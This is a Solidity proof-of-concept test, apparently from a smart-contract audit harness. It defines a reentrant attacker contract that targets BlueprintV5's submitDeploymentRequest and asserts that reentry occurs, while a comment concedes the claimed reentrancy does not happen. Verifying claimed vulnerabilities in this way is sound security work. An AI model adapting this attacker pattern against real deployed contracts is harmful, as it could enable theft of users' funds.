// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReentrantWorker_9001_L06_r1 {
    BlueprintV5 public blueprint;
    bytes32 public projectId;
    bytes32 public requestID;
    bool public reentered;
    bool public attackSuccess;

    constructor(BlueprintV5 _bp) {
        blueprint = _bp;
    }

    function attack(bytes32 _projectId, bytes32 _requestID) external {
        projectId = _projectId;
        requestID = _requestID;
        blueprint.submitDeploymentRequest(_projectId, _requestID);
        attackSuccess = true;
    }

    fallback() external {
        reentered = true;
        blueprint.submitDeploymentRequest(projectId, requestID);
    }
}

contract Exploit_9001_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attackerEOA = address(0xA11CE);
        _victim(victim);
        _attacker(attackerEOA);

        // Victim creates a deployment request (status Issued, deployWorkerAddr = 0)
        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        bytes32 reqID = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64Proposal", "https://server.url"
        );

        // Attacker deploys ReentrantWorker
        ReentrantWorker_9001_L06_r1 worker = new ReentrantWorker_9001_L06_r1(blueprint);
        _attacker(address(worker));

        // Attacker EOA triggers the worker to call submitDeploymentRequest
        vm.prank(attackerEOA);
        worker.attack(pid, reqID);

        // The claimed vulnerability is reentrancy: the fallback should have been
        // invoked during submitDeploymentRequest. It is not, because there is no
        // external call in submitDeploymentRequest.
        assertTrue(worker.reentered(), "reentrancy did not occur");
    }
}
